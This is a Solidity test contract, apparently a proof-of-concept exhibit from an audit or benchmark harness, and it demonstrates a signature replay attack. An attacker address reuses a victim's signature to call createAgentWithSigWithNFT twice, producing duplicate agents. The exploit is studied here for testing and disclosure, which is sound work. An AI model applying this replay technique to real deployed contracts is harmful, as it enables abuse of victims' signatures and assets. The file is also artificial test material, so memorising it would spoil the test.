// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_105_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        uint256 tokenId = 1;
        nft.mint(signer, tokenId);

        bytes32 pid = keccak256("replay-nft-project");
        string memory proposal = "base64Proposal";
        string memory serverURL = "serverURL";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        vm.startPrank(attacker);
        bytes32 firstRequest = blueprint.createAgentWithSigWithNFT(
            pid, proposal, address(0), serverURL, sig, tokenId
        );
        assertTrue(firstRequest != bytes32(0), "initial agent creation failed");

        bytes32 replayRequest = blueprint.createAgentWithSigWithNFT(
            pid, proposal, address(0), serverURL, sig, tokenId
        );
        vm.stopPrank();

        assertTrue(replayRequest != bytes32(0), "replay did not create duplicate agent");
    }
}
